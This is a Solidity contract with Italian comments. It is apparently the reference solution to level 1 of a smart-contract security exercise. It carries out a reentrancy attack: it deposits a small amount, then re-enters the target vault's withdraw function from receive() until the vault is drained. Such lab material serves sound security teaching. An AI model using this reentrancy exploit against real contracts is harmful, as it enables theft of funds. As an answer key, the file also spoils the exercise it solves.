// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Caveau} from "../../livelli/caveau/Caveau.sol";

/// @title Ladro del Caveau
/// @notice Soluzione di riferimento del livello 1: svuota il Caveau rientrando in preleva.
/// @dev Il bottino resta in questo contratto: non c'è una funzione per ritirarlo.
contract LadroCaveau {
    /// @notice Importo depositato per iniziare l'attacco, e quindi ottenuto a ogni prelievo.
    uint256 public constant DEPOSITO = 0.0001 ether;

    /// @notice Caveau da attaccare.
    Caveau public immutable caveau;

    /// @notice msg.value è diverso da DEPOSITO.
    error ImportoErrato();

    /// @notice Salva il bersaglio dell'attacco.
    /// @param caveau_ Caveau da attaccare.
    constructor(Caveau caveau_) {
        caveau = caveau_;
    }

    /// @notice Deposita DEPOSITO nel Caveau e avvia il primo prelievo. Va chiamata con
    ///         msg.value uguale a DEPOSITO.
    /// @dev Con un deposito più grande l'ultimo rientro potrebbe chiedere più ETH di quanti ne
    ///      restano nel Caveau, e fallirebbe tutto l'attacco.
    function attacca() external payable {
        // PATTERN: Guard Check (L7)
        if (msg.value != DEPOSITO) revert ImportoErrato();

        caveau.deposita{value: msg.value}();
        caveau.preleva();
    }

    /// @notice Eseguita quando il Caveau invia gli ETH: se ne restano abbastanza, preleva ancora.
    /// @dev Non è un ciclo: la ripetizione nasce dal rientro e si ferma quando il Caveau è vuoto.
    receive() external payable {
        if (address(caveau).balance >= DEPOSITO) {
            caveau.preleva();
        }
    }
}
